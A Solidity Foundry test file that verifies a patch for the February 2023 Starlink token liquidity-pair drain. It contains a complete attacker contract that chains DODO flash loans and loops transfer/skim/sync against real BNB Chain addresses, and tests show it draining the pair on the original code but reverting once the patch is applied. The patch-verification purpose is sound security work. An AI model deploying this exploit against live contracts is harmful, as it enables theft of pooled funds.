// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Starlink (Feb 2023) pair drain.
//
// The fix (patch/fix.diff): StarlinkCoin._transfer() divides each fee share by the live
// sum of the three shares instead of the cached sellFeeRate / buyFeeRate, which the
// owner's SetSellValues / SetBuyValues never update. At the fork block the shares are
// 0/100/0 while the cached rates are still 10 and 8, so every taxed transfer paid fee
// shares worth the whole amount ON TOP of the amount it delivered; a transfer out of the
// pair (a skim payout) therefore cost the pair ~1.92x what it sent.
//
// The patched runtime in patch/runtime/<address>.hex is the patched source compiled with
// the on-chain contract's exact compiler settings, immutables carried over; it is built
// by crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM
// Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2023-02-Starlink_exp --match-path test/Starlink_patch.sol -vv

interface IERC20 {
    function balanceOf(address owner) external view returns (uint256);
    function transfer(address to, uint256 value) external returns (bool);
    function approve(address spender, uint256 value) external returns (bool);
}

interface IStarlink is IERC20 {
    function sellFeeRate() external view returns (uint256);
    function buyFeeRate() external view returns (uint256);
    function LPSellFees() external view returns (uint256);
    function marketSellFees() external view returns (uint256);
    function burnSellFees() external view returns (uint256);
    function LPBuyFees() external view returns (uint256);
    function marketBuyFees() external view returns (uint256);
    function burnBuyFees() external view returns (uint256);
    function addressForMarketing() external view returns (address);
}

interface IRouter {
    function getAmountsOut(uint256 amountIn, address[] calldata path) external view returns (uint256[] memory amounts);
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

interface IPair {
    function getReserves() external view returns (uint112, uint112, uint32);
    function skim(address to) external;
    function sync() external;
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes memory data) external;
}

interface IDVM {
    function flashLoan(uint256 baseAmount, uint256 quoteAmount, address assetTo, bytes calldata data) external;
}

IERC20 constant WBNB = IERC20(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
IStarlink constant STARLINK = IStarlink(0x518281F34dbf5B76e6cdd3908a6972E8EC49e345);
IRouter constant ROUTER = IRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);
IPair constant PAIR = IPair(0x425444dA1410940CFdfB6A980Bd16aA7a5376d6D);

/// The DeFiHackLabs attack from test/Starlink_exp.sol (logic and constants unchanged),
/// moved into its own contract so it can run against both versions.
contract StarlinkAttacker {
    address constant dodo1 = 0x0fe261aeE0d1C4DFdDee4102E82Dd425999065F4;
    address constant dodo2 = 0x6098A5638d8D7e9Ed2f952d35B2b67c34EC6B476;
    address constant dodo3 = 0xFeAFe253802b77456B4627F8c2306a9CeBb5d681;
    uint256 dodoFlashAmount1;
    uint256 dodoFlashAmount2;
    uint256 dodoFlashAmount3;

    function run() external {
        dodoFlashAmount1 = WBNB.balanceOf(dodo1);
        IDVM(dodo1).flashLoan(dodoFlashAmount1, 0, address(this), new bytes(1));
    }

    function DPPFlashLoanCall(address, uint256, uint256, bytes calldata) external {
        if (msg.sender == dodo1) {
            dodoFlashAmount2 = WBNB.balanceOf(dodo2);
            IDVM(dodo2).flashLoan(dodoFlashAmount2, 0, address(this), new bytes(1));
            WBNB.transfer(dodo1, dodoFlashAmount1);
        } else if (msg.sender == dodo2) {
            dodoFlashAmount3 = WBNB.balanceOf(dodo3);
            IDVM(dodo3).flashLoan(dodoFlashAmount3, 0, address(this), new bytes(1));
            WBNB.transfer(dodo2, dodoFlashAmount2);
        } else if (msg.sender == dodo3) {
            WBNBToStarlink();
            while (STARLINK.balanceOf(address(PAIR)) > 1000) {
                STARLINK.transfer(address(PAIR), STARLINK.balanceOf(address(PAIR)));
                PAIR.skim(address(this));
                PAIR.sync();
            }
            StarlinkToWBNB();
            WBNB.transfer(dodo3, dodoFlashAmount3);
        }
    }

    function WBNBToStarlink() internal {
        uint256 amountIn = WBNB.balanceOf(address(this));
        WBNB.transfer(address(PAIR), WBNB.balanceOf(address(this)));
        address[] memory path = new address[](2);
        path[0] = address(WBNB);
        path[1] = address(STARLINK);
        uint256[] memory values = ROUTER.getAmountsOut(amountIn, path);
        values[1] = STARLINK.balanceOf(address(PAIR)) * 51 / 100;
        PAIR.swap(values[1], 0, address(this), "");
    }

    function StarlinkToWBNB() internal {
        STARLINK.approve(address(ROUTER), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(STARLINK);
        path[1] = address(WBNB);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            STARLINK.balanceOf(address(this)) / 2, 0, path, address(this), block.timestamp
        );
    }
}

contract StarlinkPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x518281f34dbf5b76e6cdd3908a6972e8ec49e345.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 25_729_304);
        vm.label(address(STARLINK), "Starlink");
        vm.label(address(PAIR), "Starlink/WBNB Pair");
    }

    function _applyPatch() internal {
        vm.etch(address(STARLINK), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _reserves() internal view returns (uint256 r0, uint256 r1) {
        (uint112 a, uint112 b,) = PAIR.getReserves();
        (r0, r1) = (a, b);
    }

    function _logFeeConfig() internal {
        emit log_named_uint("sellFeeRate (cached)", STARLINK.sellFeeRate());
        emit log_named_uint("LP/market/burn sell shares sum", STARLINK.LPSellFees() + STARLINK.marketSellFees() + STARLINK.burnSellFees());
        emit log_named_uint("buyFeeRate (cached)", STARLINK.buyFeeRate());
        emit log_named_uint("LP/market/burn buy shares sum", STARLINK.LPBuyFees() + STARLINK.marketBuyFees() + STARLINK.burnBuyFees());
    }

    /// Control: on the original code the attack drains the pair's WBNB.
    function test_vulnerable_exploitDrainsPair() public {
        _logFeeConfig();
        (, uint256 wbnbBefore) = _reserves();
        StarlinkAttacker attacker = new StarlinkAttacker();
        attacker.run();
        (, uint256 wbnbAfter) = _reserves();
        uint256 profit = WBNB.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker WBNB profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: pair WBNB before", wbnbBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair WBNB after", wbnbAfter, 18);
        assertGt(profit, 38 ether, "vulnerable pair should be drained");
        assertLt(wbnbAfter, 1e6, "pair WBNB reserve reduced to dust");
    }

    /// The patched token: the same attack reverts and the pair keeps its WBNB and Starlink.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        (uint256 starBefore, uint256 wbnbBefore) = _reserves();
        uint256 pairWbnbBal = WBNB.balanceOf(address(PAIR));
        StarlinkAttacker attacker = new StarlinkAttacker();
        vm.expectRevert(bytes("ERC20: transfer amount exceeds balance"));
        attacker.run();
        (uint256 starAfter, uint256 wbnbAfter) = _reserves();
        emit log_named_decimal_uint("patched: attacker WBNB", WBNB.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: pair WBNB reserve after", wbnbAfter, 18);
        emit log_named_uint("patched: pair Starlink reserve after", starAfter);
        assertEq(WBNB.balanceOf(address(attacker)), 0, "attacker gains nothing");
        assertEq(wbnbAfter, wbnbBefore, "pair WBNB reserve intact");
        assertEq(starAfter, starBefore, "pair Starlink reserve intact");
        assertEq(WBNB.balanceOf(address(PAIR)), pairWbnbBal, "pair WBNB balance intact");
    }

    /// The drain primitive itself is gone: with Starlink in hand, transfer -> skim -> sync
    /// leaves the pair's Starlink reserve where it was (it shrank ~83% per round before).
    function test_patched_skimSyncCannotShrinkReserve() public {
        _applyPatch();
        address user = makeAddr("user");
        (uint256 r0Before,) = _reserves();
        uint256 x = r0Before / 10;
        deal(address(STARLINK), user, x * 2);

        for (uint256 i = 0; i < 3; i++) {
            vm.startPrank(user);
            STARLINK.transfer(address(PAIR), x);
            PAIR.skim(user);
            PAIR.sync();
            vm.stopPrank();
        }
        (uint256 r0After,) = _reserves();
        emit log_named_uint("patched: Starlink reserve before", r0Before);
        emit log_named_uint("patched: Starlink reserve after 3 transfer/skim/sync rounds", r0After);
        assertEq(r0After, r0Before, "reserve unchanged by skim/sync");
    }

    /// The token still trades: a sell and a buy through the router cost the sender exactly
    /// the amount, the declared 10% / 8% fees go to marketing, and the buyer receives 92%.
    function test_patched_routerSellAndBuyChargeDeclaredFee() public {
        _applyPatch();
        address user = makeAddr("user");
        address marketing = STARLINK.addressForMarketing();
        uint256 amount = 1_000_000 * 1e9; // 1,000,000 Starlink
        deal(address(STARLINK), user, amount);

        // Sell: user -> pair (10% fee).
        address[] memory path = new address[](2);
        path[0] = address(STARLINK);
        path[1] = address(WBNB);
        uint256 mktBefore = STARLINK.balanceOf(marketing);
        vm.startPrank(user);
        STARLINK.approve(address(ROUTER), type(uint256).max);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(amount, 0, path, user, block.timestamp);
        vm.stopPrank();
        assertEq(STARLINK.balanceOf(user), 0, "seller debited exactly the amount");
        assertEq(STARLINK.balanceOf(marketing) - mktBefore, amount * 10 / 100, "10% sell fee to marketing");
        uint256 wbnbOut = WBNB.balanceOf(user);
        assertGt(wbnbOut, 0, "seller received WBNB");
        emit log_named_decimal_uint("patched: WBNB for 1,000,000 Starlink", wbnbOut, 18);

        // Buy: pair -> user (8% fee), paid out of the amount the pair sends.
        path[0] = address(WBNB);
        path[1] = address(STARLINK);
        (uint256 r0Before,) = _reserves();
        uint256 pairStarBefore = STARLINK.balanceOf(address(PAIR));
        uint256 expectedOut = ROUTER.getAmountsOut(wbnbOut, path)[1];
        mktBefore = STARLINK.balanceOf(marketing);
        vm.startPrank(user);
        WBNB.approve(address(ROUTER), type(uint256).max);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(wbnbOut, 0, path, user, block.timestamp);
        vm.stopPrank();
        uint256 fee = expectedOut * 8 / 100;
        assertEq(pairStarBefore - STARLINK.balanceOf(address(PAIR)), expectedOut, "pair debited exactly the swap output");
        assertEq(STARLINK.balanceOf(marketing) - mktBefore, fee, "8% buy fee to marketing");
        assertEq(STARLINK.balanceOf(user), expectedOut - fee, "buyer receives 92%");
        (uint256 r0After,) = _reserves();
        assertEq(r0Before - r0After, expectedOut, "reserve moved by the swap output only");
        emit log_named_uint("patched: Starlink bought back (after 8% fee)", STARLINK.balanceOf(user));
    }
}
